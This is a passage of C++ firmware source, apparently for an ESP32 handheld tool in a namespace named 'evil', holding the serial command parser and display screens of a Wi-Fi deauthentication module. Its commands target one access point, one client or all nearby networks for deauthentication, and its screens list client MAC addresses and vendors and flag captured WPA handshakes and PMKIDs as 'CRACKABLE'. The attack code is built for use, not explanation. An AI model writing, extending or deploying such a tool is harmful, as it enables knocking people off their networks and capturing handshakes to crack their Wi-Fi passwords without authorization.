        for (int i = 0; i < nCap_; i++) { CdAp& A = snap_[hvis_[i]]; uint8_t m; bool p, cr; cdApHs(A, &m, &p, &cr);
          Serial.printf("  [%d] %-20s ch%-2d M%s%s%s%s%s\n", hvis_[i], A.ssid[0] ? A.ssid : "<hidden>", A.channel,
            (m & 1) ? "1" : "", (m & 2) ? "2" : "", (m & 4) ? "3" : "", p ? " PMKID" : "", cr ? "  CRACKABLE" : ""); }
      } else if (!strncmp(s, "clients", 7) && sscanf(s + 7, "%d", &ai) == 1 && ai >= 0 && ai < snapN_) {
        CdAp& A = snap_[ai]; Serial.printf("Clients of [%d] %s (%d):\n", ai, A.ssid[0] ? A.ssid : "<hidden>", A.nCli);
        for (int i = 0; i < A.nCli; i++) { CdClient& C = A.cli[i]; bool crk = C.pmkid || ((C.eapol & 2) && ((C.eapol & 1) || (C.eapol & 4)));
          Serial.printf("  [%d] %02X:%02X:%02X:%02X:%02X:%02X %-10s %ddBm M%s%s%s%s %s\n", i,
            C.mac[0], C.mac[1], C.mac[2], C.mac[3], C.mac[4], C.mac[5], cdVendor(C.mac), C.rssi,
            (C.eapol & 1) ? "1" : "", (C.eapol & 2) ? "2" : "", (C.eapol & 4) ? "3" : "", C.pmkid ? "P" : "", crk ? "CRACKABLE" : ""); }
      } else if (!strncmp(s, "ap ", 3) && sscanf(s + 3, "%d", &ai) == 1 && ai >= 0 && ai < snapN_) {
        armed_ = true; tgtMode_ = 1; tgtAp_ = ai; tgtCli_ = -1; cdCaptureOn = true;
        Serial.printf("deauth AP [%d] %s\n", ai, snap_[ai].ssid[0] ? snap_[ai].ssid : "<hidden>");
      } else if (!strncmp(s, "client ", 7) && sscanf(s + 7, "%d %d", &ai, &ci) == 2 && ai >= 0 && ai < snapN_ && ci >= 0 && ci < snap_[ai].nCli) {
        armed_ = true; tgtMode_ = 1; tgtAp_ = ai; tgtCli_ = ci; cdCaptureOn = true;
        Serial.printf("deauth client [%d:%d]\n", ai, ci);
      } else if (!strcmp(s, "all")) { armed_ = true; tgtMode_ = 2; tgtAp_ = -1; tgtCli_ = -1; cdCaptureOn = true; Serial.println(F("deauth ALL")); }
      else if (!strcmp(s, "stop")) { armed_ = false; tgtMode_ = 0; cdCaptureOn = false; Serial.println(F("deauth stopped")); }
      else if (!strcmp(s, "fast")) { deep_ = false; Serial.println(F("scan FAST")); }
      else if (!strcmp(s, "deep")) { deep_ = true; Serial.println(F("scan DEEP")); }
      else if (!strncmp(s, "ch ", 3)) {                   // #30: lock/unlock a channel
        if (!strcmp(s + 3, "off")) { chLock_ = 0; Serial.println(F("channel hop")); }
        else { int cc = atoi(s + 3); if (cc >= 1 && cc <= 13) { chLock_ = cc; ch_ = (uint8_t)cc; esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); Serial.printf("channel locked %d\n", cc); }
               else Serial.println(F("ch 1-13 | ch off")); }
      }
      else if (!strcmp(s, "status")) { Serial.printf("view%d armed%d mode%d tgtAp%d tgtCli%d scan=%s chlock%d APs%d caps%d EAPOL%lu\n", view_, armed_, tgtMode_, tgtAp_, tgtCli_, deep_ ? "DEEP" : "FAST", chLock_, nVis_, nCap_, (unsigned long)cdEapolCnt); }
      else if (!strcmp(s, "exit") || !strcmp(s, "quit")) { Serial.println(F("exit")); return true; }
      else if (s[0]) Serial.println(F("? type 'help'"));
    }
    return false;
  }

  void renderApList(Context& ctx) {
    using namespace clientdeauth_detail;
    Display& d = ctx.display;
    char buf[48];
    const char* mode = armed_ ? (tgtMode_ == 2 ? "ALL" : "1AP") : (chLock_ ? "LOCK" : (deep_ ? "DEEP" : "FAST"));
    snprintf(buf, sizeof(buf), "SNIFF ch%-2d box:%-2d PPS:%-4lu %s", ch_, nVis_, (unsigned long)pps_, mode);
    line(d, 0, lay::px(d, 2), armed_ ? color::Red : color::Green, buf);
    bool crk; cdEapolLine(buf, sizeof(buf), snap_, snapN_, &crk);
    line(d, 1, lay::px(d, 15), crk ? color::Green : (cdLastEapolSet ? C_GREENYELLOW : C_DARKGREY), buf);

    const int rows = 8;
    if (apTop_ > apSel_) apTop_ = apSel_;
    if (apSel_ >= apTop_ + rows) apTop_ = apSel_ - rows + 1;
    for (int r = 0; r < rows; r++) {
      int li = apTop_ + r;
      if (li < nVis_) {
        CdAp& A = snap_[vis_[li]];
        bool cur = (li == apSel_);
        const char* nm = A.ssid[0] ? A.ssid : "<hidden>";
        uint8_t m; bool p, cr; cdApHs(A, &m, &p, &cr);
        const char* tag = cr ? " HS!" : ((m || p) ? " hs" : "");
        // scroll the focused AP SSID within its fixed 12-char field when it overflows
        // (unified AP-list marquee); the trailing meta stays put because the field is fixed-width.
        char nmwin[20]; const char* nmShown = nm;
        if (cur) {
          int cw = (int)(6 * lay::body(d)); int availW = 12 * cw;
          mq_.setFocus((uint32_t)li, nm);
          mq_.visible(d, nmwin, sizeof nmwin, availW, lay::body(d));
          nmShown = nmwin; focW_ = availW; focSz_ = lay::body(d);
        }
        snprintf(buf, sizeof(buf), "%c%-12.12s c%-2d n%-2d %d%s", cur ? '>' : ' ', nmShown, A.channel, A.nCli, A.rssi, tag);
        line(d, 2 + r, lay::px(d, 28) + r * lay::px(d, 12), cr ? color::Green : (cur ? color::White : C_LIGHTGREY), buf);
      } else line(d, 2 + r, lay::px(d, 28) + r * lay::px(d, 12), color::Black, "");
    }
    line(d, 10, d.height() - lay::px(d, 10), C_CYAN, nVis_ ? "ENT h:cap d:1AP a:ALL f:spd c:lk DEL" : "listening... (only boxes w/ clients)");
    mq_.advance(d, focW_, focSz_);   // pace the focused-SSID scroll (AP list redraws every loop)
    d.flush();
  }

  // V1 view=2 Captures page: per-AP handshake-detail list.
  void renderCapList(Context& ctx) {
    using namespace clientdeauth_detail;
    Display& d = ctx.display;
    char buf[48];
    snprintf(buf, sizeof(buf), "CAPTURES %d  (handshake detail)", nCap_);
    line(d, 0, lay::px(d, 2), C_GREENYELLOW, buf);
    line(d, 1, lay::px(d, 15), color::Black, "");

    const int rows = 8;
    if (capTop_ > capSel_) capTop_ = capSel_;
    if (capSel_ >= capTop_ + rows) capTop_ = capSel_ - rows + 1;
    for (int r = 0; r < rows; r++) {
      int li = capTop_ + r;
      if (li < nCap_) {
        CdAp& A = snap_[hvis_[li]];
        bool cur = (li == capSel_);
        uint8_t m; bool p, cr; cdApHs(A, &m, &p, &cr);
        char mm[6]; int k = 0;
        if (m & 1) mm[k++] = '1'; if (m & 2) mm[k++] = '2'; if (m & 4) mm[k++] = '3'; if (m & 8) mm[k++] = '4';
        mm[k] = 0;
        const char* nm = A.ssid[0] ? A.ssid : "<hidden>";
        snprintf(buf, sizeof(buf), "%c%-11.11s c%-2d M%s%s%s", cur ? '>' : ' ', nm, A.channel, k ? mm : "-", p ? "P" : "", cr ? " OK" : "");
        line(d, 2 + r, lay::px(d, 28) + r * lay::px(d, 12), cr ? color::Green : (cur ? color::White : C_LIGHTGREY), buf);
      } else line(d, 2 + r, lay::px(d, 28) + r * lay::px(d, 12), color::Black, "");
    }
    line(d, 10, d.height() - lay::px(d, 10), C_CYAN, nCap_ ? "ENTER clients  DEL back" : "no handshake yet  DEL back");
    d.flush();
  }

  void renderCliList(Context& ctx) {
    using namespace clientdeauth_detail;
    Display& d = ctx.display;
    char buf[48];
    CdAp& A = snap_[curAp_ < snapN_ ? curAp_ : 0];
    const char* nm = A.ssid[0] ? A.ssid : "<hidden>";
    const char* mode = !armed_ ? "" : (tgtCli_ >= 0 ? "DEAUTH1" : "DEAUTHall");
    snprintf(buf, sizeof(buf), "%-13.13s ch%-2d n%-2d %s", nm, A.channel, A.nCli, mode);
    line(d, 0, lay::px(d, 2), armed_ ? color::Red : color::Green, buf);
    bool crk; cdEapolLine(buf, sizeof(buf), snap_, snapN_, &crk);
    line(d, 1, lay::px(d, 15), crk ? color::Green : (cdLastEapolSet ? C_GREENYELLOW : C_DARKGREY), buf);

    const int rows = 8;
    if (cliTop_ > cliSel_) cliTop_ = cliSel_;
    if (cliSel_ >= cliTop_ + rows) cliTop_ = cliSel_ - rows + 1;
    for (int r = 0; r < rows; r++) {
      int li = cliTop_ + r;
      if (li < A.nCli) {
        CdClient& C = A.cli[li];
        bool cur = (li == cliSel_);
        bool tg  = (tgtCli_ == li) || (tgtCli_ == -1 && armed_);
        char hs[8]; int hk = 0;
        if (C.eapol & 1) hs[hk++] = '1'; if (C.eapol & 2) hs[hk++] = '2';
        if (C.eapol & 4) hs[hk++] = '3'; if (C.eapol & 8) hs[hk++] = '4';
        if (C.pmkid) hs[hk++] = 'P'; hs[hk] = 0;
        bool crkc = C.pmkid || ((C.eapol & 2) && ((C.eapol & 1) || (C.eapol & 4)));
        snprintf(buf, sizeof(buf), "%c%02X%02X%02X %-6.6s %d %s%s",
                 cur ? '>' : ' ', C.mac[3], C.mac[4], C.mac[5], cdVendor(C.mac), C.rssi,
                 hk ? hs : "-", tg ? " *" : "");
        line(d, 2 + r, lay::px(d, 28) + r * lay::px(d, 12), crkc ? color::Green : (cur ? color::White : C_LIGHTGREY), buf);
      } else line(d, 2 + r, lay::px(d, 28) + r * lay::px(d, 12), color::Black, "");
    }
    line(d, 10, d.height() - lay::px(d, 10), C_CYAN, "ENTER 1cli  a all  d deauth  DEL back");
    d.flush();
  }

  void freeAll() {
    using namespace clientdeauth_detail;
    free(cdAps);  cdAps = nullptr;
    free(cdCapQ); cdCapQ = nullptr;
    free(snap_);  snap_ = nullptr;
  }

  clientdeauth_detail::CdAp* snap_ = nullptr;
  bool    lowmem_ = false;
  int     snapN_ = 0, nVis_ = 0, nCap_ = 0;
  int     vis_[CD_MAX_AP];
  int     hvis_[CD_MAX_AP];
  int     view_ = 0;
  int     apSel_ = 0, apTop_ = 0, cliSel_ = 0, cliTop_ = 0, curAp_ = 0;
  int     capSel_ = 0, capTop_ = 0;
  bool    armed_ = false;
  bool    deep_ = false;
  int     chLock_ = 0;   // #30: 0 = FAST/DEEP hop, 1-13 = locked to that channel
  int     tgtMode_ = 0, tgtAp_ = -1, tgtCli_ = -1, rr_ = 0;
  uint8_t ch_ = 1;
  uint32_t lastHop_ = 0, lastPps_ = 0, lastDeauth_ = 0, pps_ = 0;
  char    sbuf_[80]; uint8_t sn_ = 0;
  String  cache_[12];
  Marquee mq_;                 // focused AP-SSID scroll (shared AP-list marquee)
  int     focW_ = 0; float focSz_ = 1.0f;
};

}  // namespace evil
